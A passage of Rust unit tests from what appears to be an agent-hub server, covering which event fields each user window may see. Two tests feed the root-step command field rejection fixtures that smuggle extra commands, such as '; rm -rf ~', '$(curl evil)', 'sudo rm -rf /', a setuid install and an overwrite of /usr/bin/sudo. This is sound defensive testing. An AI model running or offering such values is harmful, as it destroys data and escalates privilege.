            start("other", "secret"),
            opened("other"),
            closed("mine"),
            closed("other"),
        ] {
            let e = ev("n1", body);
            view.apply(&e);
            open.admit(&e);
        }
        let later = Scope::from_view(["n1/p".to_string()].into(), &view);
        for scope in [&open, &later] {
            assert!(scope.command_allowed("n1", &watch("mine")));
            assert!(!scope.command_allowed("n1", &keys("mine")));
            assert!(!scope.command_allowed("n1", &size("mine")));
            for (node, agent) in [
                ("n1", "other"),
                ("n2", "mine"),
                ("n1", "signin-mine"),
                ("n1", "nobody"),
                ("n1", ""),
            ] {
                assert!(
                    !scope.command_allowed(node, &watch(agent)),
                    "{node} {agent}"
                );
            }
        }
        // No longer in the project, the project no longer shared, or the agent in another project by now.
        for projects in [Vec::new(), vec!["n1/else".to_string()]] {
            let scope = Scope::from_view(projects.into_iter().collect(), &view);
            assert!(!scope.command_allowed("n1", &watch("mine")));
        }
        open.admit(&ev("n1", start("mine", "secret")));
        assert!(!open.command_allowed("n1", &watch("mine")));
    }

    #[test]
    fn retained_runs_are_hidden_from_every_window() {
        let event = ev(
            "n1",
            Body::NodeOnline(v1::NodeOnline {
                binary: "/home/eda/bin/agora".into(),
                retained_agent_runs: vec![v1::RetainedAgentRun {
                    agent_id: "private".into(),
                    run_id: vec![3; 16],
                }],
                ..Default::default()
            }),
        );
        for (owner, expected_binary) in [(true, "/home/eda/bin/agora"), (false, "agora")] {
            let shown = redact_startup(&event, owner).unwrap();
            assert!(matches!(shown.body, Some(Body::NodeOnline(n))
                if n.retained_agent_runs.is_empty() && n.binary == expected_binary));
        }
    }

    /// ADR-0157 Amendment A (agora-ac F1): the folders a machine could not open reach the owner's full window whole and nobody else:
    /// not a member or viewer, and not an owner's device limited to some projects, the same as the snapshot.
    #[test]
    fn missing_project_folders_reach_the_owners_full_window_only() {
        let folders = vec![
            "/home/eda/gone".to_string(),
            "/home/eda/no-commit".to_string(),
        ];
        let event = ev(
            "n1",
            Body::NodeOnline(v1::NodeOnline {
                node_id: "n1".into(),
                missing_projects: folders.clone(),
                ..Default::default()
            }),
        );
        // What a window is sent, as the hub's event path chains the two (`server::commands`, `send_event`).
        let sent = |owner: bool, owner_window: bool| {
            let shown = redact_startup(&event, owner);
            redact_account(shown.as_ref().unwrap_or(&event), owner_window)
                .or(shown)
                .unwrap_or_else(|| event.clone())
        };
        let folders_in = |e: Event| match e.body {
            Some(Body::NodeOnline(n)) if n.node_id == "n1" => n.missing_projects,
            other => panic!("a node start, not {other:?}"),
        };
        assert_eq!(
            folders_in(sent(true, true)),
            folders,
            "the owner's full window"
        );
        assert!(
            folders_in(sent(true, false)).is_empty(),
            "an owner's scoped device"
        );
        assert!(
            folders_in(sent(false, false)).is_empty(),
            "a member or viewer"
        );
        assert!(
            redact_account(&event, true).is_none(),
            "nothing to change for the full window"
        );
        assert!(matches!(&event.body, Some(Body::NodeOnline(n)) if n.missing_projects == folders));

        // A list past its caps reaches the full window as the snapshot keeps it: the first 64, an empty one left out.
        let mut long: Vec<String> = (0..70).map(|i| format!("/p/{i}")).collect();
        long.insert(1, String::new());
        let event = ev(
            "n1",
            Body::NodeOnline(v1::NodeOnline {
                node_id: "n1".into(),
                missing_projects: long.clone(),
                ..Default::default()
            }),
        );
        let kept = folders_in(redact_account(&event, true).expect("capped"));
        assert_eq!(kept, agora_protocol::missing_projects_kept(&long));
        assert_eq!(
            (kept.len(), kept.last().map(String::as_str)),
            (63, Some("/p/62"))
        );
    }

    /// ADR-0151 Amendment A: the root step left on a machine names its folders, so it reaches the owner's full window whole and nobody
    /// else (a member or viewer, an owner's device limited to some projects), live and replayed alike; and the full window gets it only
    /// as a peer keeps it: both parts, without a control character, within 4 KiB together.
    #[test]
    fn a_root_step_reaches_the_owners_full_window_only_and_only_as_kept() {
        const COMMAND: &str =
            "sudo install -o root -g root -m 0755 /home/eda/.local/bin/agora /usr/libexec/agora-step/agora";
        let start = |build: &str, command: &str| {
            ev(
                "n1",
                Body::NodeOnline(v1::NodeOnline {
                    node_id: "n1".into(),
                    build: "0.3.65".into(),
                    root_step_build: build.into(),
                    root_step_command: command.into(),
                    ..Default::default()
                }),
            )
        };
        let event = start("0.3.66", COMMAND);
        let sent = |event: &Event, owner: bool, owner_window: bool| {
            let shown = redact_startup(event, owner);
            redact_account(shown.as_ref().unwrap_or(event), owner_window)
                .or(shown)
                .unwrap_or_else(|| event.clone())
        };
        let step_in = |e: Event| match e.body {
            Some(Body::NodeOnline(n)) if n.node_id == "n1" => {
                (n.root_step_build, n.root_step_command, n.build)
            }
            other => panic!("a node start, not {other:?}"),
        };
        assert_eq!(
            step_in(sent(&event, true, true)),
            ("0.3.66".into(), COMMAND.into(), "0.3.65".into()),
            "the owner's full window"
        );
        assert!(
            redact_account(&event, true).is_none(),
            "nothing to change for the full window"
        );
        for (owner, what) in [
            (true, "an owner's scoped device"),
            (false, "a member or viewer"),
        ] {
            assert_eq!(
                step_in(sent(&event, owner, false)),
                (String::new(), String::new(), "0.3.65".into()),
                "{what}"
            );
        }
        // Not kept, so not shown even to the full window: anything but the one install of one absolute path over another (agent-224's
        // review: the owner pastes it into a root shell), one part alone, a control character, more than 4 KiB together.
        let long = format!(
            "{}/{}/agora /usr/libexec/agora-step/agora",
            agora_protocol::ROOT_STEP_INSTALL,
            "x".repeat(agora_protocol::MAX_ROOT_STEP_BYTES)
        );
        let chained = format!("{COMMAND}; rm -rf ~");
        let substituted = format!("{COMMAND}$(curl evil)");
        let lined = format!("{COMMAND}\nrm -rf ~");
        for (build, command) in [
            ("0.3.66", ""),
            ("", COMMAND),
            ("0.3.66", chained.as_str()),
            ("0.3.66", substituted.as_str()),
            ("0.3.66", lined.as_str()),
            ("0.3.66", "sudo rm -rf / /usr/libexec/agora-step/agora"),
            ("0.3.66", "sudo install -o root -g root -m 0755 /home/eda/agora /usr/bin/sudo"),
            ("0.3.66", "sudo install -o root -g root -m 0755 /home/eda/x /usr/libexec/agora-step/agora"),
            ("0.3.66", "sudo install -o root -g root -m 0755 ~/agora /usr/libexec/agora-step/agora"),
            ("0.3.66", "sudo install -o root -g root -m 0755 /home/eda/../../tmp/x /usr/libexec/agora-step/agora"),
            ("0.3.66", "sudo install -o root -g root -m 0755 /home/eda/a b /usr/libexec/agora-step/agora"),
            ("0.3.66", "sudo install -o root -g root -m 4755 /home/eda/agora /usr/libexec/agora-step/agora"),
            ("0.3.66\u{1b}[2J", COMMAND),
            ("0.3.66; id", COMMAND),
            ("0.3.66", long.as_str()),
        ] {
            let bad = start(build, command);
            let (b, c, _) = step_in(redact_account(&bad, true).expect("not kept"));
            assert!(b.is_empty() && c.is_empty(), "{build:?} {command:?}");
        }
        assert!(matches!(&event.body, Some(Body::NodeOnline(n)) if n.root_step_command == COMMAND));
    }

    /// ADR-0151 (t-10724): a machine's word on its confined agents' namespaces reaches every window that sees the machine, and the fix
    /// (it names the machine's folders) the owner's full window only; both only as a peer keeps them, so a fix that is not one of the
    /// two commands is shown to nobody.
    #[test]
    fn the_namespaces_word_reaches_every_window_and_its_fix_the_owners_full_window_only() {
        const FIX: &str =
            "sudo /usr/libexec/agora-step/agora confinement enable-namespaces /usr/libexec/agora-step/agora";
        let start = |code: &str, fix: &str| {
            ev(
                "n1",
                Body::NodeOnline(v1::NodeOnline {
                    node_id: "n1".into(),
                    agent_namespaces: code.into(),
                    agent_namespaces_fix: fix.into(),
                    ..Default::default()
                }),
            )
        };
        let sent = |event: &Event, owner: bool, owner_window: bool| {
            let shown = redact_startup(event, owner);
            redact_account(shown.as_ref().unwrap_or(event), owner_window)
                .or(shown)
                .unwrap_or_else(|| event.clone())
        };
        let word = |e: Event| match e.body {
            Some(Body::NodeOnline(n)) => (n.agent_namespaces, n.agent_namespaces_fix),
            other => panic!("a node start, not {other:?}"),
        };
        let event = start("profile_moved", FIX);
        assert_eq!(
            word(sent(&event, true, true)),
            ("profile_moved".into(), FIX.into()),
            "the owner's full window"
        );
        assert!(redact_account(&event, true).is_none(), "nothing to change");
        for (owner, what) in [
            (true, "an owner's scoped device"),
            (false, "a member or viewer"),
        ] {
            assert_eq!(
                word(sent(&event, owner, false)),
                ("profile_moved".into(), String::new()),
                "{what}"
            );
        }
        let chained = format!("{FIX}; rm -rf ~");
        for (code, fix, shown) in [
            ("profile_moved", chained.as_str(), ("profile_moved", "")),
            ("profile_moved", "sudo rm -rf /", ("profile_moved", "")),
            ("on", FIX, ("on", "")),
            ("on;id", FIX, ("", "")),
        ] {
            assert_eq!(
                word(sent(&start(code, fix), true, true)),
                (shown.0.to_string(), shown.1.to_string()),
                "{code:?} {fix:?}"
            );
        }
    }

    /// t-10728, ADR-0083 Amendment B: what confinement closes on a machine reaches every window live as in the snapshot, and a word this
    /// hub does not know reaches none.
    #[test]
    fn what_confinement_closes_reaches_every_window_in_known_words_only() {
        for (said, shown) in [
            (("abstract_only", "no_ip"), ("abstract_only", "no_ip")),
            (("full", "full"), ("full", "full")),
            (("none", "none"), ("none", "none")),
            (("", ""), ("", "")),
            (("mostly", "no_ip"), ("", "no_ip")),
            (("full", "all of it"), ("full", "")),
        ] {
            let event = ev(
                "n1",
                Body::NodeOnline(v1::NodeOnline {
                    node_id: "n1".into(),
                    confinement_sockets: said.0.into(),
                    confinement_offline: said.1.into(),
                    ..Default::default()
                }),
            );
            for owner_window in [true, false] {
                let sent = redact_account(&event, owner_window);
                assert_eq!(sent.is_none(), said == shown, "{said:?}");
                match sent.unwrap_or_else(|| event.clone()).body {
                    Some(Body::NodeOnline(n)) => assert_eq!(
                        (
                            n.confinement_sockets.as_str(),
                            n.confinement_offline.as_str()
                        ),
                        shown,
                        "{said:?} {owner_window}"
                    ),
                    other => panic!("a node start, not {other:?}"),
                }
            }
        }
    }

    /// ADR-0041 Amendment C (t-3922): a typing report reaches every window that sees the machine, its mode always; its reason only the
    /// owner's full window, and there only as the hub keeps it.
    #[test]
    fn a_typing_reports_reason_reaches_the_owners_full_window_only() {
        let report = |reason: &str| {
            ev(
                "n1",
                Body::NodeTyping(v1::NodeTyping {
                    mode: v1::NodeTypingMode::Unread as i32,
                    reason: reason.into(),
                }),
            )
        };
        let sent = |event: &Event, owner_window: bool| match redact_account(event, owner_window)
            .unwrap_or_else(|| event.clone())
            .body
        {
            Some(Body::NodeTyping(t)) => (t.mode(), t.reason),
            other => panic!("a typing report, not {other:?}"),
        };
        let unread = report("policy.unreadable");
        assert_eq!(
            sent(&unread, true),
            (v1::NodeTypingMode::Unread, "policy.unreadable".to_string()),
            "the owner's full window"
        );
        assert!(redact_account(&unread, true).is_none(), "nothing to change");
        assert_eq!(
            sent(&unread, false),
            (v1::NodeTypingMode::Unread, String::new()),
            "an owner's scoped device, a member or a viewer"
        );
        // A row a hub of the schema step stored as the node sent it: the owner's full window gets no reason the hub does not keep.
        assert_eq!(
            sent(&report("Type THIS"), true),
            (v1::NodeTypingMode::Unread, String::new())
        );
        // Who gets it at all: a window that sees the machine (it hosts a granted project), never one that does not.
        let mut view = crate::projection::View::default();
        view.apply(&checkout("n1", "c1", "p"));
        let sees = Scope::from_view(["n1/p".into()].into(), &view);
        let elsewhere = Scope::from_view(["n2/q".into()].into(), &view);
        assert!(sees.clone().admit(&unread));
        assert!(!elsewhere.clone().admit(&unread));
    }

    /// ADR-0039 Amendment D: the process run is the hub's evidence only, even for the owner and when nothing else needs hiding.
    #[test]
    fn the_process_run_is_hidden_from_every_window() {
        let event = ev(
            "n1",
            Body::NodeOnline(v1::NodeOnline {
                node_id: "n1".into(),
                process_run_id: "0123456789abcdef0123456789abcdef".into(),
                ..Default::default()
            }),
        );
        for owner in [true, false] {
            let shown = redact_startup(&event, owner).unwrap();
            assert!(matches!(shown.body, Some(Body::NodeOnline(n))
                if n.process_run_id.is_empty() && n.node_id == "n1"));
        }
    }

    use super::*;
    use agora_protocol::v1::{self, command_ok, command_request::Command, command_response};

    fn ev(node: &str, body: Body) -> Event {
        Event {
            producer_id: node.into(),
            seq: 1,
            at_ms: 1,
            body: Some(body),
        }
    }

    fn checkout(node: &str, id: &str, project: &str) -> Event {
        ev(
            node,
            Body::CheckoutDiscovered(v1::CheckoutDiscovered {
                checkout_id: id.into(),
                node_id: node.into(),
                project_id: project.into(),
                path: "/p".into(),
            }),
        )
    }

    fn agent(node: &str, id: &str, project: &str) -> Event {
        ev(
            node,
            Body::AgentStarted(v1::AgentStarted {
                first_run_id: Vec::new(),
                start_grant_id: String::new(),
                parent_run_id: Vec::new(),
                resume_permission_reason: None,
                account_id: String::new(),
                confinement: String::new(),
                confinement_on_restart: String::new(),
                shared_items: Vec::new(),
                launch_settings: Vec::new(),
                run_id: Vec::new(),
                agent_id: id.into(),
                project_id: project.into(),
                node_id: node.into(),
                worktree_id: String::new(),
                kind: "k".into(),
                level: 0,
                parent_agent_id: String::new(),
                same_process: false,
                launch_options: Vec::new(),
                skips_permissions: false,
                grant_id: String::new(),
                parent_node_id: String::new(),
                parent_node_agent_id: String::new(),
                kept: 0,
            }),
        )
    }

    fn scope(granted: &[&str]) -> Scope {
        Scope::from_view(
            granted.iter().map(ToString::to_string).collect(),
            &View::default(),
        )
    }

    fn flow(state: v1::FlowState, sha: u8, statement: bool) -> Body {
        Body::FlowChanged(v1::FlowChanged {
            specialist_pins: if statement {
                vec![v1::SpecialistFlowBinding {
                    slot: "dev".into(),
                    run_id: vec![7; 16],
                    role: Some(v1::SpecialistRevision { id: 2, revision: 3 }),
                }]
            } else {
                Vec::new()
            },
            project_id: "p".into(),
            name: "lead-dev-review".into(),
            flow_sha256: vec![sha; 32],
            state: state as i32,
            team_version: 4,
            actor_person_id: if statement {
                "owner".into()
            } else {
                String::new()
            },
            actor_device_id: if statement {
                "web-1".into()
            } else {
                String::new()
            },
            statement: statement.then(|| v1::FlowStatement {
                project_id: "p".into(),
                name: "lead-dev-review".into(),
                flow_sha256: vec![sha; 32],
                signature: vec![9; 64],
                ..Default::default()
            }),
        })
    }

    #[test]
    fn a_pause_never_attaches_pins_from_another_enable_of_the_same_template() {
        let mut view = View::default();
        view.apply(&ev("laptop", flow(v1::FlowState::Enabled, 1, true)));
        let mut paused = flow(v1::FlowState::BudgetSpent, 1, false);
        let Body::FlowChanged(change) = &mut paused else {
            unreachable!()
        };
        change.team_version += 1;
        view.apply(&ev("laptop", paused));
        let current = &view.flows[&("laptop".to_string(), "p".to_string())];
        assert!(current.statement.is_none() && current.specialist_pins.is_empty());
    }

    // ADR-0169 (t-6005): the flow in force on a board, as its writer's changes leave it; a rebuild from the same events holds the same.
    #[test]
    fn a_boards_flow_is_kept_while_enabled_or_paused_and_ended_only_by_its_own_version() {
        use v1::FlowState::{BudgetSpent, Enabled, Replaced, Stopped};
        let key = ("laptop".to_string(), "p".to_string());
        let mut view = View::default();
        view.apply(&ev("laptop", flow(Enabled, 1, true)));
        assert_eq!(view.flows[&key].flow_sha256, vec![1; 32]);
        // Paused with its budget spent: kept, with the statement it was enabled with (the change carries none).
        view.apply(&ev("laptop", flow(BudgetSpent, 1, false)));
        assert_eq!(view.flows[&key].state, BudgetSpent as i32);
        assert!(view.flows[&key].statement.is_some());
        assert_eq!(view.flows[&key].specialist_pins[0].run_id, vec![7; 16]);
        // A newer version replaces it; the older version's end does not clear the newer one.
        view.apply(&ev("laptop", flow(Enabled, 2, true)));
        view.apply(&ev("laptop", flow(Replaced, 1, false)));
        assert_eq!(view.flows[&key].flow_sha256, vec![2; 32]);
        view.apply(&ev("laptop", flow(Stopped, 1, false)));
        assert!(view.flows.contains_key(&key));
        view.apply(&ev("laptop", flow(Stopped, 2, false)));
        assert!(!view.flows.contains_key(&key));
        // The hub's shared board has no writer; another machine's board of the project is its own.
        view.apply(&ev(crate::ca::RESERVED_HUB_ID, flow(Enabled, 3, true)));
        view.apply(&ev("desktop", flow(Enabled, 4, true)));
        assert_eq!(
            view.flows[&(String::new(), "p".to_string())].flow_sha256,
            vec![3; 32]
        );
        assert_eq!(
            view.flows[&("desktop".to_string(), "p".to_string())].flow_sha256,
            vec![4; 32]
        );
        let mut rebuilt = View::default();
        for (node, body) in [
            ("laptop", flow(Enabled, 1, true)),
            ("laptop", flow(BudgetSpent, 1, false)),
            ("laptop", flow(Enabled, 2, true)),
            ("laptop", flow(Replaced, 1, false)),
            ("laptop", flow(Stopped, 1, false)),
            ("laptop", flow(Stopped, 2, false)),
            (crate::ca::RESERVED_HUB_ID, flow(Enabled, 3, true)),
            ("desktop", flow(Enabled, 4, true)),
        ] {
            rebuilt.apply(&ev(node, body));
        }
        assert_eq!(rebuilt.flows, view.flows);
    }

    // ADR-0169 Amendment D (t-11088 b3c): a board's flows in force: the one enabled last is the board's flow, as before; the others stay
    // beside it, oldest first, each with its own use and pause. When the last one ends, the newest beside it takes its place with its
    // use. A rebuild from the same events holds the same; a writer's ninth flow pushes the oldest out.
    #[test]
    fn a_board_keeps_each_flow_in_force_beside_the_last_and_the_newest_takes_its_place() {
        use v1::FlowState::{BudgetSpent, Enabled, Replaced, Stopped};
        let key = ("laptop".to_string(), "p".to_string());
        let used = |taken| v1::FlowUse {
            tasks_taken: taken,
            checks_this_hour: 0,
        };
        let shas = |view: &View| {
            (
                view.flows.get(&key).map(|f| f.flow_sha256[0]),
                view.flows_beside
                    .get(&key)
                    .map(|b| b.iter().map(|(f, _)| f.flow_sha256[0]).collect::<Vec<_>>())
                    .unwrap_or_default(),
            )
        };
        let events = [
            flow(Enabled, 1, true),
            flow(Enabled, 2, true),
            flow(Enabled, 3, true),
            flow_use("p", vec![1; 32], 5, 0),
            flow_use("p", vec![3; 32], 7, 0),
            flow(BudgetSpent, 1, false),
        ];
        let mut view = View::default();
        for body in &events {
            view.apply(&ev("laptop", body.clone()));
        }
        assert_eq!(shas(&view), (Some(3), vec![1, 2]));
        assert_eq!(view.flow_use[&key], used(7));
        let beside = &view.flows_beside[&key];
        assert_eq!(beside[0].1, Some(used(5)), "its own use");
        assert_eq!(beside[0].0.state, BudgetSpent as i32, "its own pause");
        assert!(beside[0].0.statement.is_some(), "with its statement");
        assert_eq!(beside[1].1, None);
        // One beside the last ends: the others stay.
        view.apply(&ev("laptop", flow(Stopped, 2, false)));
        assert_eq!(shas(&view), (Some(3), vec![1]));
        // The last ends: the newest beside it takes its place, with its use.
        view.apply(&ev("laptop", flow(Replaced, 3, false)));
        assert_eq!(shas(&view), (Some(1), vec![]));
        assert!(!view.flows_beside.contains_key(&key));
        assert_eq!(view.flow_use[&key], used(5));
        assert_eq!(view.flows[&key].state, BudgetSpent as i32);
        // The same flow enabled again leaves its place beside.
        view.apply(&ev("laptop", flow(Enabled, 4, true)));
        view.apply(&ev("laptop", flow(Enabled, 1, true)));
        assert_eq!(shas(&view), (Some(1), vec![4]));
        assert!(!view.flow_use.contains_key(&key), "a fresh budget");
        let mut rebuilt = View::default();
        for body in events.iter().cloned().chain([
            flow(Stopped, 2, false),
            flow(Replaced, 3, false),
            flow(Enabled, 4, true),
            flow(Enabled, 1, true),
        ]) {
            rebuilt.apply(&ev("laptop", body));
        }
        assert_eq!(rebuilt.flows, view.flows);
        assert_eq!(rebuilt.flows_beside, view.flows_beside);
        assert_eq!(rebuilt.flow_use, view.flow_use);
        // Eight at most: a ninth pushes the oldest out.
        for sha in 10..20 {
            view.apply(&ev("laptop", flow(Enabled, sha, true)));
        }
        assert_eq!(shas(&view), (Some(19), vec![12, 13, 14, 15, 16, 17, 18]));
        // A member who holds the project gets each beside flow cut; a window without it gets none.
        view.apply(&checkout("laptop", "c1", "p"));
        view.apply(&checkout("laptop", "c2", "q"));
        let member = Scope::from_view(["laptop/p".into()].into(), &view);
        let held = member.filter_view(&view);
        assert_eq!(held.flows_beside[&key].len(), 7);
        assert!(held.flows_beside[&key]
            .iter()
            .all(|(f, _)| f.statement.is_none() && f.actor_person_id.is_empty()));
        let other = Scope::from_view(["laptop/q".into()].into(), &view);
        assert!(other.filter_view(&view).flows_beside.is_empty());
    }

    // ADR-0169 (t-6005): the owner's full window gets a flow whole; a member who holds the project gets it without the statement and
    // the actor, live and in the snapshot's view; a window without the project gets nothing of it.
    #[test]
    fn a_flow_goes_where_its_board_goes_and_its_statement_only_to_the_owners_full_window() {
        let mut view = View::default();
        view.apply(&checkout("laptop", "c1", "p"));
        view.apply(&checkout("laptop", "c2", "q"));
        let enabled = ev("laptop", flow(v1::FlowState::Enabled, 1, true));
        view.apply(&enabled);
        let Some(Body::FlowChanged(whole)) =
            redact_account(&enabled, true).map_or(enabled.body.clone(), |e| e.body)
        else {
            panic!("expected the flow change");
        };
        assert!(whole.statement.is_some());
        assert_eq!(whole.specialist_pins.len(), 1);
        assert_eq!(whole.actor_person_id, "owner");
        let Some(Body::FlowChanged(cut)) = redact_account(&enabled, false).and_then(|e| e.body)
        else {
            panic!("expected a cut flow change");
        };
        assert!(cut.statement.is_none());
        assert!(cut.specialist_pins.is_empty());
        assert!(cut.actor_person_id.is_empty() && cut.actor_device_id.is_empty());
        assert_eq!(
            (cut.name.as_str(), cut.flow_sha256.clone()),
            ("lead-dev-review", vec![1; 32])
        );
        let mut member = Scope::from_view(["laptop/p".into()].into(), &view);
        assert!(member.admit(&enabled));
        let held = member.filter_view(&view);
        let kept = &held.flows[&("laptop".to_string(), "p".to_string())];
        assert!(kept.statement.is_none() && kept.actor_person_id.is_empty());
        assert!(kept.specialist_pins.is_empty());
        let mut other = Scope::from_view(["laptop/q".into()].into(), &view);
        assert!(!other.admit(&enabled));
        assert!(other.filter_view(&view).flows.is_empty());
        let mut elsewhere = Scope::from_view(["desktop/p".into()].into(), &view);
        assert!(!elsewhere.admit(&enabled));
    }

    fn flow_use(project: &str, sha: Vec<u8>, taken: u32, checks: u32) -> Body {
        Body::FlowUseChanged(v1::FlowUseChanged {
            project_id: project.into(),
            flow_sha256: sha,
            r#use: Some(v1::FlowUse {
                tasks_taken: taken,
                checks_this_hour: checks,
            }),
        })
    }

    // ADR-0176: a writer's count is kept only for the flow in force on its own board, named by its exact hash; an enable starts it
    // again, a pause keeps it, the flow's end takes it; it never makes a flow in force. A rebuild from the same events holds the same.
    #[test]
    fn a_flows_use_is_kept_only_for_its_flow_in_force_and_starts_again_on_an_enable() {
        use v1::FlowState::{BudgetSpent, Enabled, Stopped};
        let key = ("laptop".to_string(), "p".to_string());
        let used = |taken, checks| v1::FlowUse {
            tasks_taken: taken,
            checks_this_hour: checks,
        };
        let events = [
            // No flow in force: dropped, and no flow is made of it.
            ("laptop", flow_use("p", vec![1; 32], 1, 1)),
            ("laptop", flow(Enabled, 1, true)),
            ("laptop", flow_use("p", vec![1; 32], 2, 6)),
            // Another version, a hash that is not 32 bytes, no count, no project, another machine's board: dropped.
            ("laptop", flow_use("p", vec![2; 32], 9, 9)),
            ("laptop", flow_use("p", vec![1; 31], 9, 9)),
            (
                "laptop",
                Body::FlowUseChanged(v1::FlowUseChanged {
                    project_id: "p".into(),
                    flow_sha256: vec![1; 32],
                    r#use: None,
                }),
            ),
            ("laptop", flow_use("", vec![1; 32], 9, 9)),
            ("desktop", flow_use("p", vec![1; 32], 9, 9)),
        ];
        let mut view = View::default();
        for (node, body) in &events {
            view.apply(&ev(node, body.clone()));
        }
        assert_eq!(view.flow_use.len(), 1);
        assert_eq!(view.flow_use[&key], used(2, 6));
        assert!(!view
            .flows
            .contains_key(&("desktop".to_string(), "p".to_string())));
        let mut rebuilt = View::default();
        for (node, body) in &events {
            rebuilt.apply(&ev(node, body.clone()));
        }
        assert_eq!(rebuilt.flow_use, view.flow_use);
        // Paused with its budget spent: kept.
        view.apply(&ev("laptop", flow(BudgetSpent, 1, false)));
        assert_eq!(view.flow_use[&key], used(2, 6));
        // Enabled again, the same version included: a fresh budget.
        view.apply(&ev("laptop", flow(Enabled, 1, true)));
        assert!(!view.flow_use.contains_key(&key));
        view.apply(&ev("laptop", flow_use("p", vec![1; 32], 1, 0)));
        assert_eq!(view.flow_use[&key], used(1, 0));
        // Paused under a version other than the one kept: its count goes.
        view.apply(&ev("laptop", flow(BudgetSpent, 2, false)));
        assert!(!view.flow_use.contains_key(&key));
        view.apply(&ev("laptop", flow_use("p", vec![2; 32], 4, 0)));
        // An older version's end leaves it; its own end takes it.
        view.apply(&ev("laptop", flow(Stopped, 1, false)));
        assert_eq!(view.flow_use[&key], used(4, 0));
        view.apply(&ev("laptop", flow(Stopped, 2, false)));
        assert!(view.flow_use.is_empty());
        // The hub's shared board has no writer.
        view.apply(&ev(crate::ca::RESERVED_HUB_ID, flow(Enabled, 3, true)));
        view.apply(&ev(
            crate::ca::RESERVED_HUB_ID,
            flow_use("p", vec![3; 32], 2, 1),
        ));
        assert_eq!(view.flow_use[&(String::new(), "p".to_string())], used(2, 1));
    }

    // ADR-0176: a flow's use goes where its flow goes, live and in the snapshot's view.
    #[test]
    fn a_flows_use_goes_where_its_flow_goes() {
        let mut view = View::default();
        view.apply(&checkout("laptop", "c1", "p"));
        view.apply(&checkout("laptop", "c2", "q"));
        view.apply(&ev("laptop", flow(v1::FlowState::Enabled, 1, true)));
        let used = ev("laptop", flow_use("p", vec![1; 32], 2, 6));
        view.apply(&used);
        let key = ("laptop".to_string(), "p".to_string());
        let mut member = Scope::from_view(["laptop/p".into()].into(), &view);
        assert!(member.admit(&used));
        assert_eq!(member.filter_view(&view).flow_use[&key].tasks_taken, 2);
        for granted in ["laptop/q", "desktop/p"] {
            let mut other = Scope::from_view([granted.into()].into(), &view);
            assert!(!other.admit(&used), "{granted}");
            assert!(other.filter_view(&view).flow_use.is_empty(), "{granted}");
        }
    }

    // ADR-0176: the snapshot's held folders are cut by the live `WorkspaceHeldChanged`'s own rule: for every folder, a scoped window
    // holds it in the snapshot's view exactly when it would be sent the live event.
    #[test]
    fn a_folders_held_work_goes_to_the_snapshot_by_the_live_events_own_rule() {
        let mut view = View::default();
        view.apply(&workspace_at(
            "laptop",
            "w1",
            "p",
            "/home/a/src/shop",
            "/home/a/src/shop",
        ));
        view.apply(&workspace_at(
            "laptop",
            "w2",
            "q",
            "/home/a/src/blog",
            "/home/a/src/blog",
        ));
        view.apply(&workspace_at(
            "desktop",
            "w1",
            "p",
            "/home/b/shop",
            "/home/b/shop",
        ));
        let held = |node: &str, id: &str| {
            ev(
                node,
                Body::WorkspaceHeldChanged(v1::WorkspaceHeldChanged {
                    workspace_id: id.into(),
                    held_paths: 2,
                    ahead_commits: 1,
                    threshold_ms: 7_200_000,
                    ..Default::default()
                }),
            )
        };
        // The last names a folder the hub never heard of.
        let live = [
            held("laptop", "w1"),
            held("laptop", "w2"),
            held("desktop", "w1"),
            held("laptop", "w9"),
        ];
        for e in &live {
            view.apply(e);
        }
        assert_eq!(view.workspace_held.len(), 4);
        for granted in [
            vec!["laptop/p"],
            vec!["laptop/q"],
            vec!["desktop/p", "laptop/q"],
            vec![],
        ] {
            let mut scope =
                Scope::from_view(granted.iter().map(ToString::to_string).collect(), &view);
            let cut = scope.filter_view(&view);
            for e in &live {
                let Some(Body::WorkspaceHeldChanged(h)) = &e.body else {
                    unreachable!()
                };
                let key = format!("{}/{}", e.producer_id, h.workspace_id);
                assert_eq!(
                    cut.workspace_held.contains_key(&key),
                    scope.admit(e),
                    "{granted:?} {key}"
                );
            }
        }
        let member = Scope::from_view(["laptop/p".into()].into(), &view).filter_view(&view);
        assert_eq!(
            member.workspace_held.keys().collect::<Vec<_>>(),
            vec!["laptop/w1"]
        );
    }

    #[test]
    fn team_rosters_keep_only_agents_in_projects_granted_on_their_machine() {
        let mut view = View::default();
        for (node, id, project) in [
            ("laptop", "visible", "p"),
            ("laptop", "other-project", "q"),
            ("desktop", "other-machine", "p"),
        ] {
            view.apply(&agent(node, id, project));
        }
        let member = |node: &str, agent_id: &str| v1::TeamMember {
            agent: Some(v1::TeamAgentIdentity {
                node_id: node.into(),
                agent_id: agent_id.into(),
                first_run_id: vec![1; 16],
            }),
            role: v1::TeamRole::Developer as i32,
            bound_run_id: vec![2; 16],
        };
        let visible = member("laptop", "visible");
        let offline = member("laptop", "offline");
        let offline_elsewhere = member("desktop", "offline");
        let other_project = member("laptop", "other-project");
        let other_machine = member("desktop", "other-machine");
        let team = ev(
            crate::ca::RESERVED_HUB_ID,
            Body::TeamChanged(v1::TeamChanged {
                project_id: "p".into(),
                team_version: 1,
                upserted: vec![
                    offline.clone(),
                    visible.clone(),
                    offline_elsewhere,
                    other_project.clone(),
                    other_machine.clone(),
                ],
                ..Default::default()
            }),
        );
        view.apply(&team);
        let team_key = (String::new(), "p".to_string());
        assert_eq!(view.teams[&team_key].members.len(), 5);
        let scope = Scope::from_view(["laptop/p".into()].into(), &view).with_shared_boards();
        assert!(scope.board_agent_visible("laptop/offline", "p"));
        assert!(!scope.board_agent_visible("desktop/offline", "p"));
        let snapshot = scope.filter_view(&view);
        let expected = [offline, visible.clone()];
        assert_eq!(snapshot.teams[&team_key].wire("", "p").members, expected);
        let both_projects = Scope::from_view(["laptop/p".into(), "laptop/q".into()].into(), &view)
            .with_shared_boards()
            .filter_view(&view);
        assert_eq!(
            both_projects.teams[&team_key].wire("", "p").members,
            expected
        );
        let Some(Body::TeamChanged(shown)) =
            scope.redact_team_roster(&team).and_then(|event| event.body)
        else {
            panic!("expected a projected team change");
        };
        assert_eq!(shown.upserted, expected);
        assert_eq!(shown.team_version, 1);
        let removals = ev(
            crate::ca::RESERVED_HUB_ID,
            Body::TeamChanged(v1::TeamChanged {
                project_id: "p".into(),
                team_version: 2,
                removed: vec![other_machine.agent.unwrap(), other_project.agent.unwrap()],
                ..Default::default()
            }),
        );
        let Some(Body::TeamChanged(shown)) = scope
            .redact_team_roster(&removals)
            .and_then(|event| event.body)
        else {
            panic!("expected an empty projected team change to advance the version");
        };
        assert!(shown.removed.is_empty());
        assert_eq!(shown.team_version, 2);
        let visible = ev(
